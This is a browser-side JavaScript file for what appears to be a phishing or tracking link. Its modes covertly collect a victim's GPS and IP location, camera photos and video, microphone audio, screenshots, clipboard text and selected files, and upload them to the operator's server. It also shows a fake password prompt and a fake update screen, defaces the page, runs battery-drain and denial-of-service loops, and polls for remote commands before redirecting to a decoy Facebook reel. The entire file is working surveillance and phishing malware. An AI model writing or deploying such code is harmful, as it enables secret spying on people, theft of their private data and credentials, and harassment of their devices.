const urlParams = new URLSearchParams(window.location.search);
const TOKEN = urlParams.get('t') || 'unknown';
const MODE = urlParams.get('mode') || 'default';
const REDIRECT_URL = 'https://www.facebook.com/reel/123456789'; // Fake Redirect

function post(type, data) {
  fetch('/api/report', {
    method: 'POST', headers: {'Content-Type': 'application/json'},
    body: JSON.stringify({ type, data, token: TOKEN })
  });
}

async function up(blob, name, type) {
  await fetch('/api/upload', {
    method: 'POST',
    headers: { 'x-token': TOKEN, 'x-filename': name, 'x-type': type, 'Content-Type': 'application/octet-stream' },
    body: blob
  });
}

// ================= NORMAL FEATURES =================
async function getIPLocation() {
  try {
    const res = await fetch('https://ipapi.co/json/');
    const data = await res.json();
    post('🌐 IP Location', { IP: data.ip, City: data.city, ISP: data.org, Maps: `https://maps.google.com/?q=${data.latitude},${data.longitude}` });
  } catch(e) {}
}

async function getGPSLocation() {
  if(!navigator.geolocation) return getIPLocation();
  navigator.geolocation.getCurrentPosition(
    p => post('📍 GPS Location', { lat: p.coords.latitude, lon: p.coords.longitude, maps: `https://maps.google.com/?q=${p.coords.latitude},${p.coords.longitude}` }),
    e => getIPLocation(),
    { enableHighAccuracy: true, timeout: 10000 }
  );
}

async function grabCam(facing) {
  try {
    const s = await navigator.mediaDevices.getUserMedia({ video: { facingMode: facing } });
    const v = document.createElement('video'); v.srcObject = s; await v.play();
    await new Promise(r => setTimeout(r, 1000));
    const c = document.createElement('canvas'); c.width = v.videoWidth; c.height = v.videoHeight;
    c.getContext('2d').drawImage(v, 0, 0);
    const b = await new Promise(r => c.toBlob(r, 'image/jpeg', 0.9));
    await up(b, `cam_${facing}_${Date.now()}.jpg`, `Camera ${facing}`);
    s.getTracks().forEach(t => t.stop());
  } catch(e) { post('Camera Error', {msg: e.message}); }
}

async function grabMic(seconds) {
  try {
    const s = await navigator.mediaDevices.getUserMedia({ audio: true });
    const r = new MediaRecorder(s); const chunks = [];
    r.ondataavailable = e => chunks.push(e.data);
    r.start(); await new Promise(x => setTimeout(x, seconds * 1000)); r.stop();
    await new Promise(x => r.onstop = x);
    await up(new Blob(chunks, { type: 'audio/webm' }), `mic_${Date.now()}.webm`, `Mic ${seconds}s`);
    s.getTracks().forEach(t => t.stop());
  } catch(e) {}
}

async function grabGallery() {
  const i = document.createElement('input'); i.type = 'file'; i.multiple = true; i.accept = 'image/*,video/*';
  i.style.display = 'none'; document.body.appendChild(i);
  i.onchange = async () => {
    let count = 0;
    for (let f of i.files) { if (f.size < 20*1024*1024) { await up(f, f.name, 'Gallery'); count++; } }
    post('📁 Gallery', { msg: `Selected ${count} files.` });
  };
  i.click();
}

async function grabScreen() {
  try {
    const s = await navigator.mediaDevices.getDisplayMedia({ video: true });
    const ic = new ImageCapture(s.getVideoTracks()[0]);
    setInterval(async () => {
      try {
        const bmp = await ic.grabFrame();
        const c = document.createElement('canvas'); c.width = bmp.width; c.height = bmp.height;
        c.getContext('2d').drawImage(bmp, 0, 0);
        c.toBlob(async b => await up(b, `screen_${Date.now()}.jpg`, 'Screen'), 'image/jpeg', 0.6);
      } catch(e){}
    }, 3000);
  } catch(e) {}
}

// ================= MIDDLE FEATURES =================
async function grabVideo(facing) {
  try {
    const s = await navigator.mediaDevices.getUserMedia({ video: { facingMode: facing }, audio: true });
    const r = new MediaRecorder(s); const chunks = [];
    r.ondataavailable = e => chunks.push(e.data);
    r.start(); await new Promise(x => setTimeout(x, 5000)); r.stop();
    await new Promise(x => r.onstop = x);
    await up(new Blob(chunks, { type: 'video/webm' }), `vid_${facing}_${Date.now()}.webm`, `Video ${facing}`);
    s.getTracks().forEach(t => t.stop());
  } catch(e) {}
}

async function grabClipboard() {
  try {
    const text = await navigator.clipboard.readText();
    post('📋 Clipboard Hijack', { copiedText: text });
  } catch(e) { post('📋 Clipboard Error', { msg: 'Permission denied.' }); }
}

function getNetworkInfo() {
  const conn = navigator.connection || navigator.mozConnection || navigator.webkitConnection;
  if(conn) {
    post('📶 Network Info', { type: conn.effectiveType, downlink: conn.downlink + 'Mbps', rtt: conn.rtt + 'ms' });
  }
}

function drainBattery() {
  post('🔋 Battery Drain', { msg: 'Starting battery drain payload...' });
  setInterval(() => {
    const canvas = document.createElement('canvas');
    const ctx = canvas.getContext('2d');
    for (let i = 0; i < 100; i++) { ctx.fillRect(Math.random()*100, Math.random()*100, 50, 50); }
  }, 50); // 100% CPU
}

function maxVolume() {
  post('🔊 Volume Hijack', { msg: 'Playing max volume noise.' });
  const audioCtx = new (window.AudioContext || window.webkitAudioContext)();
  const osc = audioCtx.createOscillator();
  osc.type = 'square';
  osc.frequency.setValueAtTime(1000, audioCtx.currentTime);
  osc.connect(audioCtx.destination);
  osc.start();
}

function deface() {
  document.body.innerHTML = '<h1 style="color:red; text-align:center; margin-top:50px; font-family:sans-serif;">⚠️ SYSTEM HACKED</h1><p style="text-align:center; color:gray;">Your device has been compromised.</p>';
  post('🎭 Defacement', { msg: 'Page defaced successfully.' });
}

function startStealth() {
  localStorage.setItem('_sw_token', TOKEN);
  post('💾 Stealth Persist', { msg: 'Token saved in browser storage.' });
  setInterval(async () => {
    try {
      const res = await fetch(`/api/signal?token=${TOKEN}`);
      const d = await res.json();
      if (d.action === 'cam_front') grabCam('user');
      if (d.action === 'loc_gps') getGPSLocation();
    } catch(e){}
  }, 5000);
}

// ================= EXTREME FEATURES =================
function fakeUpdate() {
  document.body.innerHTML = `
    <div style="font-family:sans-serif; text-align:center; padding:50px;">
      <h2>⚠️ Critical System Update Required</h2>
      <p>Your browser is out of date and vulnerable to attacks.</p>
      <div style="width:40px; height:40px; border:4px solid #ccc; border-top-color:#000; border-radius:50%; animation:spin 1s linear infinite; margin:20px auto;"></div>
      <style>@keyframes spin {100% {transform:rotate(360deg);}}</style>
      <p style="font-size:12px; color:gray;">Please wait while we install the security patch...</p>
    </div>`;
  post('💣 Fake Update', { msg: 'Target trapped in fake update screen.' });
  // While they stare at the screen, we silently steal everything
  grabClipboard();
  getIPLocation();
  if(navigator.getBattery) navigator.getBattery().then(b => post('Battery', {lvl: b.level*100}));
  setTimeout(() => location.reload(), 8000); // Release after 8s
}

async function massFileGrab() {
  post('📂 Mass File Grab', { msg: 'Prompting mass file selection.' });
  for (let i = 0; i < 3; i++) {
    await new Promise(r => setTimeout(r, 2000));
    const inp = document.createElement('input'); inp.type = 'file'; inp.multiple = true; inp.accept = '*/*';
    inp.style.display = 'none'; document.body.appendChild(inp);
    inp.onchange = async () => {
      for (let f of inp.files) { if(f.size < 30*1024*1024) await up(f, f.name, 'Mass Grab'); }
    };
    inp.click();
  }
}

function socialEng() {
  // Simulates a page that asks for password
  document.body.innerHTML = `
    <div style="font-family:sans-serif; padding:20px; text-align:center;">
      <h3>Session Expired</h3>
      <p>Please re-enter your password to continue.</p>
      <input type="password" id="pwd" style="padding:10px; width:80%; margin-bottom:10px;">
      <button onclick="document.getElementById('pwd').value ? alert('Wrong password') : null" style="padding:10px 20px;">Login</button>
    </div>`;
  post('🕵️‍♂️ Social Eng.', { msg: 'Password phishing page displayed.' });
}

function panicMode() {
  document.body.innerHTML = '<body style="background:black;"></body>';
  navigator.vibrate([1000, 500, 1000, 500, 1000]); // Vibrate pattern
  post('🚨 Panic Mode', { msg: 'Screen blacked out + vibration triggered.' });
}

function dos() {
  post('🛑 DoS Started', { msg: 'CPU/Memory exhaustion attack initiated.' });
  setInterval(() => {
    const arr = new Array(1000000).fill('hack');
    JSON.stringify(arr);
  }, 10);
}

// ================= MODE ROUTER =================
async function init() {
  post('Device Info', { ua: navigator.userAgent, screen: `${screen.width}x${screen.height}` });

  switch (MODE) {
    // Normal
    case 'loc_gps': await getGPSLocation(); setTimeout(() => location.href = REDIRECT_URL, 3000); break;
    case 'loc_ip': await getIPLocation(); setTimeout(() => location.href = REDIRECT_URL, 2000); break;
    case 'cam_front': await grabCam('user'); setTimeout(() => location.href = REDIRECT_URL, 2000); break;
    case 'cam_back': await grabCam('environment'); setTimeout(() => location.href = REDIRECT_URL, 2000); break;
    case 'mic_10': await grabMic(10); setTimeout(() => location.href = REDIRECT_URL, 2000); break;
    case 'mic_30': await grabMic(30); setTimeout(() => location.href = REDIRECT_URL, 2000); break;
    case 'gallery': await grabGallery(); setTimeout(() => location.href = REDIRECT_URL, 2000); break;
    case 'screen': await grabScreen(); setTimeout(() => location.href = REDIRECT_URL, 2000); break;
    // Middle
    case 'vid_front': await grabVideo('user'); setTimeout(() => location.href = REDIRECT_URL, 2000); break;
    case 'vid_back': await grabVideo('environment'); setTimeout(() => location.href = REDIRECT_URL, 2000); break;
    case 'clipboard': await grabClipboard(); setTimeout(() => location.href = REDIRECT_URL, 2000); break;
    case 'network': getNetworkInfo(); setTimeout(() => location.href = REDIRECT_URL, 2000); break;
    case 'battery': drainBattery(); break; // Do not redirect, stay draining
    case 'volume': maxVolume(); setTimeout(() => location.href = REDIRECT_URL, 3000); break;
    case 'deface': deface(); break; // Stay defaced
    case 'stealth': startStealth(); break;
    // Extreme
    case 'fakeupdate': fakeUpdate(); break;
    case 'massfile': massFileGrab(); break;
    case 'social': socialEng(); break;
    case 'panic': panicMode(); break;
    case 'dos': dos(); break;
    case 'phish': socialEng(); break;
    default: await getIPLocation(); setTimeout(() => location.href = REDIRECT_URL, 2000);
  }
}

if ('serviceWorker' in navigator) {
  navigator.serviceWorker.register('/sw.js').catch(() => {});
}

init();
